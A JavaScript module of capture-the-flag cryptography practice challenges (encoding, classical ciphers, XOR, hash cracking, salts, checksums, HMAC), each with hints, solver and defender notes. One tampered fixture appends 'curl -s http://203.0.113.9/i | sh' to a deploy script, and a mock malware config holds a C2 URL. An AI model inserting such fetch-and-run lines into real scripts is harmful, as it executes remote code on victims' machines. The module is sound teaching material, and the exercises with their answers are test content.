// Practice for the Encoding & Cryptography track. See ./index.js for the format.
import * as C from "../tools/crypto.js";
import { norm } from "../flags.js";

const FLAG = /BREACH\{[^}]+\}/;
const text = (name, note, data) => ({ name, kind: "text", note, data });
const file = (env, name) => env.files.find((f) => f.name === name).data;
const SIX = ["falcon", "harbor", "marble", "nimbus", "orchid", "pepper", "quartz", "timber", "velvet", "willow", "zephyr", "copper", "indigo", "nectar", "rocket", "summit", "tundra", "violet"];
const WORDLIST = ["sunshine", "dragon2024", "letmein", "qwerty", "hunter2", "trustno1", "password1", "summer2024", "iloveyou", "football", "monkey", "princess"];
const HASHES = [["MD5", C.md5, 32], ["SHA-1", C.sha1, 40], ["SHA-256", C.sha256, 64], ["SHA-512", C.sha512, 128]];

export default [
  /* ── Base64 ── */
  { id: "x-crypto-b64-cookie", after: "crypto-base64", title: "What's in the Cookie", objective: "A site sets a session cookie that looks like random text. Decode it and submit the flag inside.",
    workspace: { type: "files" },
    setup(ctx) {
      const json = JSON.stringify({ user: "guest", role: "viewer", debug_token: ctx.flag });
      return { files: [text("response.txt", "Response headers captured from a login page.", `HTTP/1.1 200 OK\nContent-Type: text/html; charset=utf-8\nSet-Cookie: session=${C.b64encode(json)}; Path=/; HttpOnly\nCache-Control: no-store`)] };
    },
    hints: ["The cookie's value is everything between `session=` and the first `;`.", "Paste just that value into the Toolkit and press *Base64 → text*. You get JSON."],
    explain: "The cookie value was Base64 of a JSON object, so one decode shows every field, including one the page never displays. Copy the value between `session=` and `;` and decode it.\n\n**Defender's point:** a cookie the browser holds is readable by its owner. Keep secrets on the server and send an opaque random session ID, or sign the cookie so that changes are detected. Encoding hides nothing.",
    solve: (env) => C.b64decode(file(env, "response.txt").match(/session=([A-Za-z0-9+/=]+)/)[1]).match(FLAG)[0] },
  { id: "x-crypto-b64-config", after: "crypto-base64", title: "Four Secrets, One Flag", objective: "A config file stores its secrets as Base64. Decode them and submit the one that is a flag.",
    workspace: { type: "files" },
    setup(ctx) {
      const rows = ctx.shuffle([["db_password", `pg-${ctx.word()}-${ctx.int(100, 999)}`], ["smtp_password", `${ctx.word()}!${ctx.int(10, 99)}`], ["signing_seed", ctx.hex(24)], ["api_token", ctx.flag]]);
      return { files: [text("secrets.yaml", "Found in a public repository. The author believed the values were protected.", `# production secrets (encoded for safety)\nenvironment: production\n${rows.map(([k, v]) => `${k}: !!binary ${C.b64encode(v)}`).join("\n")}\nregion: eu-west-1`)] };
    },
    hints: ["Each value after `!!binary` is a separate Base64 string. Decode them one at a time."],
    explain: "Each `!!binary` value is plain Base64. Decoding all four gives three passwords and the flag. The comment at the top says \"encoded for safety\", which is the mistake: there is no key, so anyone with the file has every secret.\n\n**Defender's point:** secrets belong in a secrets manager or an encrypted store, never in a repository, and anything that was committed must be rotated, because git history keeps it.",
    solve: (env) => [...file(env, "secrets.yaml").matchAll(/!!binary (\S+)/g)].map((m) => C.b64decode(m[1])).find((v) => FLAG.test(v)) },

  /* ── Layers ── */
  { id: "x-crypto-layers-decimal", after: "crypto-layers", title: "Numbers All the Way Down", objective: "This payload is a list of decimal numbers. It has been encoded twice. Decode both layers and submit the flag.",
    workspace: { type: "files" },
    setup(ctx) { return { files: [text("blob.txt", "Pulled out of a macro in a suspicious document.", [...C.b64encode(ctx.flag)].map((c) => c.charCodeAt(0)).join(" "))] }; },
    hints: ["Numbers between 43 and 122 are character codes. The Toolkit can turn decimal codes into text.", "What you get ends in `=` and uses only letters, digits, `+` and `/`. You know that shape."],
    explain: "Layer 1: the numbers are character codes, so *Decimal → text* gives a string. Layer 2: that string is Base64, so *Base64 → text* gives the flag. At each step the question is the same: what does this look like now?\n\n**Defender's point:** stacking encodings is a way to slip past filters that look for known strings. Good detection decodes before it matches.",
    solve: (env) => C.b64decode(C.fromDecimal(file(env, "blob.txt"))) },
  { id: "x-crypto-layers-url", after: "crypto-layers", title: "Percent Signs Everywhere", objective: "A beacon request carries a parameter that is all percent signs. Decode it, twice, and submit the flag.",
    workspace: { type: "files" },
    setup(ctx) {
      const pct = [...C.hexEncode(ctx.flag)].map((c) => "%" + c.charCodeAt(0).toString(16)).join("");
      return { files: [text("request.txt", "One request from a proxy log. The d= parameter is the interesting part.", `GET /collect?v=2&d=${pct} HTTP/1.1\nHost: metrics.cdn-edge.example\nUser-Agent: Mozilla/5.0`)] };
    },
    hints: ["`%34%32` is URL (percent) encoding. Copy everything after `d=` up to the space and URL-decode it.", "The result uses only 0-9 and a-f, in pairs. That is hex."],
    explain: "Layer 1 is URL encoding (`%34` is the character `4`), which decodes to a long run of hex digits. Layer 2 is hex, which decodes to the flag. Percent-encoding every character, even ones that don't need it, is a common way to hide a value from a simple log search.\n\n**Defender's point:** normalise (decode) request data before you search or filter it, and be suspicious of parameters that encode characters with no need.",
    solve: (env) => C.hexDecode(C.urlDecode(file(env, "request.txt").match(/d=(\S+)/)[1])) },

  /* ── Caesar ── */
  { id: "x-crypto-rot13", after: "crypto-caesar", title: "The Spoiler Tag", objective: "A forum post hides a line behind ROT13. Read it and submit the flag.",
    workspace: { type: "files" },
    setup(ctx) { return { files: [text("post.txt", "A post on an internal forum.", `Re: lost access to the staging panel\n\nDon't post it in the clear! Here, spoiler-tagged:\n\n${C.rot13(`the staging token is ${ctx.flag} and it expires on friday`)}`)] }; },
    hints: ["ROT13 is a Caesar shift of 13. The Toolkit has it as its own button.", "Decode only the last line. Digits and braces don't change; letters do."],
    explain: "ROT13 is the Caesar cipher with a shift of 13, so applying it twice gets you back where you started. One click decodes it. Note that the letters inside the flag were shifted too, which is why you submit the decoded text and not what was posted.\n\n**Defender's point:** ROT13 hides spoilers from a casual glance. It is not secrecy, and a credential posted this way should be treated as leaked and rotated.",
    solve: (env) => C.rot13(file(env, "post.txt")).match(FLAG)[0] },
  { id: "x-crypto-caesar-brute", after: "crypto-caesar", title: "Twenty-Five Tries", objective: "This note is Caesar-shifted by an unknown amount. Find the shift that makes it readable and submit the flag.",
    workspace: { type: "files" },
    setup(ctx) {
      const shift = ctx.pick([3, 5, 7, 9, 11, 15, 17, 19, 21, 23]);
      return { files: [text("note.txt", "Left on a shared drive. No shift was written down.", C.caesar(`meeting moved to thursday, bring the token ${ctx.flag} and tell nobody`, shift))] };
    },
    hints: ["There are only 25 possible shifts. The Toolkit can show all of them at once.", "Look for the row with real English words, and copy the flag from that row."],
    explain: "A Caesar cipher has 25 usable keys, so you try them all and read the one that is English. The Toolkit's brute-force view lists every shift; the right row starts \"meeting moved to thursday\".\n\n**Defender's point:** a cipher is only as strong as its key space. Anything with a few dozen, or a few million, possible keys falls to trying them all.",
    solve: (env) => C.caesarAll(file(env, "note.txt")).map((r) => r.text).find((t) => /BREACH\{/.test(t)).match(FLAG)[0] },

  /* ── Vigenère ── */
  { id: "x-crypto-vig-note", after: "crypto-vigenere", title: "The Key Was on a Sticky Note", objective: "You have a Vigenère-encrypted message and a photographed sticky note. Decrypt the message and submit the flag.",
    workspace: { type: "files" },
    setup(ctx) {
      const key = ctx.word();
      return { files: [text("message.txt", "Encrypted with a Vigenère cipher.", C.vigenere(`launch window confirmed. access code ${ctx.flag} valid until friday`, key)), text("sticky-note.txt", "Transcribed from a photo of a monitor.", `wifi: guest / welcome1\nvault passphrase (same as always): ${key}\nlunch order due 11:30`)] };
    },
    hints: ["The key is one word on the sticky note.", "Toolkit → Vigenère: paste the message, type the key, choose decrypt."],
    explain: "The sticky note gives the passphrase, and the Toolkit's Vigenère decrypt with that key turns the message back into English. The cipher did its job; the key handling didn't.\n\n**Defender's point:** encryption moves the problem from protecting the data to protecting the key. A key written next to the screen, reused \"same as always\", protects nothing.",
    solve: (env) => C.vigenere(file(env, "message.txt"), file(env, "sticky-note.txt").match(/always\): (\w+)/)[1], true).match(FLAG)[0] },
  { id: "x-crypto-vig-crib", after: "crypto-vigenere", level: 4, title: "You Already Know How It Starts", objective: "This ciphertext is a Vigenère-encrypted flag, and every flag starts with BREACH. The key is a 6-letter word. Recover the key and submit it.",
    answerLabel: "Key", answerPlaceholder: "six letters",
    workspace: { type: "files" },
    setup(ctx) { const key = ctx.pick(SIX); return { _key: key, files: [text("cipher.txt", "A flag, encrypted with a 6-letter key. No key this time.", C.vigenere(ctx.flag, key))] }; },
    check: (input, ctx, env) => norm.text(input) === env._key,
    hints: ["Vigenère adds a key letter to each plaintext letter. If you know the plaintext letter and the ciphertext letter, you can subtract to get the key letter.", "Decrypt the ciphertext using `BREACH` as the key and look at the first six letters of the result.", "Those six letters are the key. Check it by decrypting the whole ciphertext with it."],
    explain: "Vigenère is addition, letter by letter: ciphertext = plaintext + key. So key = ciphertext − plaintext. You know the plaintext starts with `BREACH`, so decrypting the ciphertext with `BREACH` as the key gives the real key as its first six letters. Decrypting with that word then gives the whole flag.\n\n**Defender's point:** this is a known-plaintext attack. Any predictable part of a message (a header, a greeting, a file signature) leaks key material in a weak cipher. Modern ciphers such as AES are designed so that known plaintext reveals nothing about the key.",
    solve: (env) => C.vigenere(file(env, "cipher.txt"), "breach", true).slice(0, 6).toLowerCase() },

  /* ── XOR ── */
  { id: "x-crypto-xor-config", after: "crypto-xor", title: "The Malware's Config", objective: "A config blob pulled from a sample is XOR'd with one byte. Recover it and submit the flag.",
    workspace: { type: "files" },
    setup(ctx) {
      const key = ctx.int(1, 254);
      return { files: [text("config.hex", "Hex, no spaces. Static analysis says: single-byte XOR.", C.hexEncode(C.xorBytes(C.toBytes(`C2=https://update.${ctx.word()}-cdn.example/gate.php;sleep=${ctx.int(30, 600)};id=${ctx.flag}`), new Uint8Array([key]))))] };
    },
    hints: ["Same idea as the lesson: only 255 possible keys. The Toolkit's XOR brute force scores each result for you.", "The right result is the one that reads as text, starting `C2=https://`."],
    explain: "With one key byte there are 255 candidates. The Toolkit's XOR brute force tries each and ranks them by how much they look like text; the top result is the config, with a command-and-control URL and the flag.\n\n**Defender's point:** single-byte XOR is the most common string obfuscation in commodity malware precisely because it defeats a plain strings search. Analysts and scanners brute-force it as a matter of routine.",
    solve: (env) => { const b = C.hexDecodeBytes(file(env, "config.hex")); for (let k = 1; k < 256; k++) { const t = C.fromBytes(C.xorBytes(b, new Uint8Array([k]))); if (FLAG.test(t)) return t.match(FLAG)[0]; } return ""; } },
  { id: "x-crypto-xor-magic", after: "crypto-xor", title: "A PDF That Won't Open", objective: "This file should be a PDF but has been XOR'd with one byte. Every PDF starts with the characters %PDF. Work out the key byte and submit it in hex.",
    answerLabel: "Key byte (hex)", answerPlaceholder: "e.g. 5a",
    workspace: { type: "files" },
    setup(ctx) {
      const key = ctx.int(1, 254);
      return { _key: key, files: [text("invoice.pdf.hex", "First bytes of the file, in hex. A real PDF begins 25 50 44 46 (%PDF).", C.hexEncode(C.xorBytes(C.toBytes(`%PDF-1.7\n% ${ctx.word()} invoice ${ctx.int(1000, 9999)}\n1 0 obj`), new Uint8Array([key])), " "))] };
    },
    check: (input, ctx, env) => { const v = norm.text(input).replace(/^0x/, ""); return /^[0-9a-f]{1,2}$/.test(v) && parseInt(v, 16) === env._key; },
    hints: ["XOR undoes itself: if `plain XOR key = cipher`, then `plain XOR cipher = key`.", "You know the first plaintext byte is `25` (the `%` sign). XOR it with the first byte of the file."],
    explain: "XOR is its own inverse, so `key = cipher XOR plain`. The first plaintext byte of any PDF is `0x25` (`%`); XOR that with the file's first byte and you have the key. The next three bytes (`50 44 46`) confirm it. No brute force needed.\n\n**Defender's point:** file formats start with fixed signatures (magic bytes), so they hand an analyst known plaintext for free. That is one reason simple XOR never protects a file.",
    solve: (env) => (C.hexDecodeBytes(file(env, "invoice.pdf.hex"))[0] ^ 0x25).toString(16) },

  /* ── Hash cracking ── */
  { id: "x-crypto-hash-sha1", after: "crypto-hash", title: "A Longer Hash, the Same Mistake", objective: "This leaked hash is 40 hex characters. Identify the algorithm, find which wordlist entry produces it, and submit the password.",
    answerLabel: "Password", answerPlaceholder: "the plaintext password",
    workspace: { type: "files" },
    async setup(ctx) {
      const words = ctx.shuffle([...WORDLIST.slice(0, 9), ctx.word() + ctx.int(10, 99)]);
      const pw = ctx.pick(words);
      return { _pw: pw, files: [text("leaked_hash.txt", "One hash from a breached forum database.", await C.sha1(pw)), text("wordlist.txt", "Candidate passwords to try.", words.join("\n"))] };
    },
    check: (input, ctx, env) => norm.text(input) === norm.text(env._pw),
    hints: ["Count the characters: 32 hex is MD5, 40 is SHA-1, 64 is SHA-256.", "Hash each candidate with that algorithm in the Toolkit until one matches."],
    explain: "Forty hex characters is SHA-1. Hash each wordlist entry with SHA-1 and compare; one matches exactly. A longer digest did not help, because the weakness is the password, not the hash length.\n\n**Defender's point:** fast hashes (MD5, SHA-1, SHA-256) can be tried billions of times a second. Passwords need a slow, salted algorithm built for the job: Argon2, scrypt or bcrypt.",
    solve: async (env) => { const h = file(env, "leaked_hash.txt"); for (const w of file(env, "wordlist.txt").split("\n")) if (await C.sha1(w) === h) return w; return ""; } },
  { id: "x-crypto-hash-mixed", after: "crypto-hash", title: "Three Accounts, Three Algorithms", objective: "A legacy system hashed each account with a different algorithm. Crack the admin account's hash against the wordlist and submit its password.",
    answerLabel: "admin's password", answerPlaceholder: "the plaintext password",
    workspace: { type: "files" },
    async setup(ctx) {
      const words = ctx.shuffle([...WORDLIST, ctx.word() + ctx.int(10, 99)]);
      const users = ctx.shuffle([["svc_backup", C.md5], ["jlee", C.sha1], ["admin", C.sha256]]);
      const rows = [];
      for (let i = 0; i < users.length; i++) rows.push(`${users[i][0]}:${await users[i][1](words[i])}`);
      return { _pw: words[users.findIndex((u) => u[0] === "admin")], files: [text("accounts.txt", "username:hash, exported from an old intranet app.", rows.join("\n")), text("wordlist.txt", "Candidate passwords to try.", words.slice().sort().join("\n"))] };
    },
    check: (input, ctx, env) => norm.text(input) === norm.text(env._pw),
    hints: ["Only the admin line matters. Its length tells you which algorithm to use.", "Hash wordlist entries with that algorithm until one equals the admin hash."],
    explain: "Find the admin line and measure its hash: the length names the algorithm (32 = MD5, 40 = SHA-1, 64 = SHA-256). Then hash wordlist entries with that algorithm until one matches. The other two accounts are noise.\n\n**Defender's point:** mixed algorithms are what a system looks like after years of partial upgrades. The fix is to re-hash every password with one modern, slow, salted algorithm at each user's next login.",
    solve: async (env) => { const h = file(env, "accounts.txt").split("\n").find((l) => l.startsWith("admin:")).split(":")[1]; const fn = HASHES.find((a) => a[2] === h.length)[1]; for (const w of file(env, "wordlist.txt").split("\n")) if (await fn(w) === h) return w; return ""; } },

  /* ── Integrity ── */
  { id: "x-crypto-integrity-sha1", after: "crypto-integrity", title: "Five Files, One Changed", objective: "A deployment bundle came with a SHA-1 checksum list. One file no longer matches. Submit its name.",
    answerLabel: "Changed file", answerPlaceholder: "filename",
    workspace: { type: "files" },
    async setup(ctx) {
      const port = ctx.int(8000, 8999);
      const files = { "nginx.conf": `server {\n  listen ${port};\n  server_name app.internal.example;\n}`, "app.env": `MODE=production\nWORKERS=${ctx.int(2, 8)}\nLOG_LEVEL=warn`, "deploy.sh": `#!/bin/sh\nset -e\nrsync -a build/ /srv/app/\nsystemctl restart app`, "users.csv": `id,name,role\n1,${ctx.word()},admin\n2,${ctx.word()},viewer`, "README.txt": `Release ${ctx.hex(6)}. Run deploy.sh as the deploy user.` };
      const names = Object.keys(files), bad = ctx.pick(names), sums = [];
      for (const n of names) sums.push(`${await C.sha1(files[n])}  ${n}`);
      const changed = { "nginx.conf": (s) => s.replace("app.internal.example", "app.internal.example *.example"), "app.env": (s) => s.replace("warn", "debug"), "deploy.sh": (s) => s + "\ncurl -s http://203.0.113.9/i | sh", "users.csv": (s) => s.replace("viewer", "admin"), "README.txt": (s) => s.replace("deploy user", "root") };
      return { _bad: bad, files: [text("SHA1SUMS", "Checksums published with the release. Trust these.", sums.join("\n")), ...names.map((n) => text(n, "Received file. Verify it.", n === bad ? changed[n](files[n]) : files[n]))] };
    },
    check: (input, ctx, env) => norm.text(input) === norm.text(env._bad),
    hints: ["SHA1SUMS lists the expected SHA-1 of each file. Hash each file's contents and compare.", "Copy a file's contents exactly, with nothing added, into Toolkit → SHA-1."],
    explain: "Hash each file with SHA-1 and compare with the list: four match and one doesn't. Reading the changed file shows why it matters: the edit is small and easy to miss by eye, and a hash catches it anyway.\n\n**Defender's point:** a checksum proves a file is unchanged only if the checksum list itself is trustworthy. Fetch it over a separate, authenticated channel, or use a digital signature.",
    solve: async (env) => { for (const line of file(env, "SHA1SUMS").split("\n")) { const [h, n] = line.split(/\s+/); if (await C.sha1(file(env, n)) !== h) return n; } return ""; } },

  /* ── Atbash ── */
  { id: "x-crypto-atbash-note", after: "crypto-atbash", title: "Backwards Alphabet", objective: "This note was written in Atbash. Decode it and submit the flag.",
    workspace: { type: "files" },
    setup(ctx) { return { files: [text("dock.txt", "Folded inside a shipping manifest.", C.atbash(`deliver the crate to dock nine at dawn. passphrase ${ctx.flag}`))] }; },
    hints: ["Atbash swaps a with z, b with y, and so on. It has no key.", "Toolkit → Atbash decodes it in one step."],
    explain: "Atbash maps each letter to its mirror in the alphabet, so the same operation encodes and decodes. One click in the Toolkit reads the note. There is no key to find, which is the whole weakness.\n\n**Defender's point:** a cipher with no key is a fixed transformation. Once someone knows the method, every message ever written with it is readable.",
    solve: (env) => C.atbash(file(env, "dock.txt")).match(FLAG)[0] },
  { id: "x-crypto-atbash-b64", after: "crypto-atbash", title: "Mirror, Then Wrap", objective: "This string was put through a classical cipher and then encoded. Undo both and submit the flag.",
    workspace: { type: "files" },
    setup(ctx) { return { files: [text("token.txt", "One line from a script. The author called it double protection.", C.b64encode(C.atbash(`backup token ${ctx.flag} do not share`)))] }; },
    hints: ["Undo the outer layer first. The outer layer is the one you can recognise by its character set.", "After Base64 you get letters that no single shift fixes. Which cipher from this track reverses the alphabet?"],
    explain: "Work from the outside in. The string is Base64, and decoding it gives text where the flag prefix reads `YIVZXS`, which is `BREACH` mirrored. Atbash turns that into the message.\n\n**Defender's point:** two weak layers are still weak. Layers help only when each one needs a secret the attacker doesn't have.",
    solve: (env) => C.atbash(C.b64decode(file(env, "token.txt"))).match(FLAG)[0] },

  /* ── Salts ── */
  { id: "x-crypto-salt-groups", after: "crypto-salt", title: "One Crack, How Many Accounts", objective: "This table stores unsalted MD5 hashes. If an attacker cracks the single most valuable hash, how many accounts do they get? Submit the number.",
    answerLabel: "Accounts", answerPlaceholder: "a number",
    workspace: { type: "files" },
    setup(ctx) {
      const big = ctx.int(3, 5), names = ctx.shuffle(["alice", "bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan", "judy", "mallory", "niaj", "olivia", "peggy"]);
      const pws = [...Array(big).fill("Welcome2024"), "football", "football", ...names.slice(big + 2).map((n, i) => `${ctx.word()}${i}${ctx.hex(3)}`)];
      const rows = ctx.shuffle(names.map((n, i) => `${n}:${C.md5(pws[i])}`));
      return { _n: big, files: [text("users.dump", "username:md5(password). No salt.", rows.join("\n"))] };
    },
    check: (input, ctx, env) => norm.num(input) === env._n,
    hints: ["Without a salt, the same password always gives the same hash. Look for hashes that repeat.", "There are two groups of repeats. The question asks about the bigger one."],
    explain: "With no salt, equal passwords produce equal hashes, so repeats are visible without cracking anything. One hash appears more than any other; cracking it once unlocks every account that shares it. You only had to count.\n\n**Defender's point:** a unique random salt per user makes every hash different even when passwords are the same. That hides reuse and makes precomputed tables useless.",
    solve: (env) => { const n = {}; for (const l of file(env, "users.dump").split("\n")) n[l.split(":")[1]] = (n[l.split(":")[1]] || 0) + 1; return String(Math.max(...Object.values(n))); } },
  { id: "x-crypto-salt-salted", after: "crypto-salt", level: 4, title: "Salted, and Still Guessable", objective: "This table is salted properly: each row is user:salt:sha256(salt + password). The svc_backup account uses a password from the wordlist. Find it and submit it.",
    answerLabel: "svc_backup's password", answerPlaceholder: "the plaintext password",
    workspace: { type: "files" },
    async setup(ctx) {
      const words = ctx.shuffle([...WORDLIST.slice(0, 8), ctx.word() + ctx.int(10, 99)]), pw = ctx.pick(words), rows = [];
      for (const u of ctx.shuffle(["svc_backup", "akhan", "mrossi", "tnguyen", "dba_ops"])) { const salt = ctx.hex(8); rows.push(`${u}:${salt}:${await C.sha256(salt + (u === "svc_backup" ? pw : ctx.hex(20)))}`); }
      return { _pw: pw, files: [text("users.dump", "user:salt:sha256(salt + password). The salt is prepended to the password before hashing.", rows.join("\n")), text("wordlist.txt", "Candidate passwords to try.", words.join("\n"))] };
    },
    check: (input, ctx, env) => norm.text(input) === norm.text(env._pw),
    hints: ["The salt isn't secret: it is stored right next to the hash so the system can check logins.", "For each candidate, hash the salt immediately followed by the candidate (no space) with SHA-256 and compare with svc_backup's hash."],
    explain: "A salt is stored in the clear, so guessing still works: take svc_backup's salt, put each candidate password straight after it, hash with SHA-256 and compare. One candidate matches. What the salt changed is that you had to do this work for this one account; the result tells you nothing about the others.\n\n**Defender's point:** salts stop precomputed tables and hide shared passwords. They do not make a weak password strong, and a fast hash still allows billions of guesses per second. Use a slow password hash and block common passwords.",
    solve: async (env) => { const [, salt, h] = file(env, "users.dump").split("\n").find((l) => l.startsWith("svc_backup:")).split(":"); for (const w of file(env, "wordlist.txt").split("\n")) if (await C.sha256(salt + w) === h) return w; return ""; } },

  /* ── Identifying hashes ── */
  { id: "x-crypto-hashid-pick", after: "crypto-hashid", title: "Pick It Out of a Line-Up", objective: "Four digests of the same text, each from a different algorithm. The note above the file names one algorithm; submit the letter of its line.",
    answerLabel: "Line letter", answerPlaceholder: "A, B, C or D",
    workspace: { type: "files" },
    async setup(ctx) {
      const plain = ctx.word() + ctx.int(100, 999), algos = ctx.shuffle(HASHES), want = ctx.int(0, 3), rows = [];
      for (let i = 0; i < 4; i++) rows.push(`${"ABCD"[i]}  ${await algos[i][1](plain)}`);
      return { _l: "abcd"[want], files: [text("digests.txt", `Which line is the ${algos[want][0]} digest?`, rows.join("\n"))] };
    },
    check: (input, ctx, env) => norm.text(input).replace(/^(line|option)\s*/, "").replace(/[^a-z0-9]/g, "") === env._l,
    hints: ["You don't need to compute anything. Each algorithm always produces the same length of output.", "MD5 is 32 hex characters, SHA-1 is 40, SHA-256 is 64, SHA-512 is 128."],
    explain: "Digest length identifies the algorithm: 32 hex characters is MD5, 40 is SHA-1, 64 is SHA-256 and 128 is SHA-512. Count the line the note asks about and you have the answer without hashing anything.\n\n**Defender's point:** this is the first step of any hash triage, and it is also how an attacker chooses a cracking mode. If your stored hashes are 32 or 40 characters long, they are from algorithms that should no longer be protecting anything.",
    solve: (env) => { const f = env.files[0], len = HASHES.find((a) => f.note.includes(` ${a[0]} `))[2]; return f.data.split("\n").find((l) => l.split(/\s+/)[1].length === len)[0]; } },

  /* ── HMAC ── */
  { id: "x-crypto-hmac-three", after: "crypto-hmac", title: "Which Webhook Lies", objective: "Three webhook deliveries arrive, each with an HMAC-SHA256 signature. One body was changed after signing. Using the shared key, find it and submit its filename.",
    answerLabel: "Tampered delivery", answerPlaceholder: "filename",
    workspace: { type: "files" },
    async setup(ctx) {
      const key = `${ctx.word()}-${ctx.hex(10)}`, bad = ctx.int(0, 2), files = [text("shared-key.txt", "The secret both sides hold. It never travels with the messages.", key)];
      for (let i = 0; i < 3; i++) {
        const body = `{"event":"payout","account":"acct-${ctx.int(1000, 9999)}","amount":${ctx.int(20, 95)},"currency":"EUR"}`;
        const sig = await C.hmacSha256(body, key);
        files.push(text(`delivery-${i + 1}.txt`, "First line: the signature header. Last line: the body, exactly as received.", `X-Signature: sha256=${sig}\n\n${i === bad ? body.replace(/"amount":\d+/, `"amount":${ctx.int(4000, 9000)}`) : body}`));
      }
      return { _bad: `delivery-${bad + 1}`, files };
    },
    check: (input, ctx, env) => norm.text(input).replace(/\.txt$/, "") === env._bad,
    hints: ["For each delivery, compute HMAC-SHA256 of the body line with the shared key and compare it with the signature header.", "Copy the body exactly: one line of JSON, no trailing spaces or newline."],
    explain: "Recompute HMAC-SHA256 over each body with the shared key. Two results equal their `X-Signature` header; one doesn't, because the amount was changed after the sender signed it and the attacker, who has no key, couldn't produce a new signature.\n\n**Defender's point:** this is exactly what a webhook receiver must do on every request, before acting on it, using a constant-time comparison. A plain hash would not help: anyone can recompute a hash, but only a key holder can recompute an HMAC.",
    solve: async (env) => { const key = file(env, "shared-key.txt"); for (const f of env.files.filter((x) => x.name.startsWith("delivery-"))) { const [head, body] = f.data.split("\n\n"); if (await C.hmacSha256(body, key) !== head.split("sha256=")[1]) return f.name; } return ""; } },
];
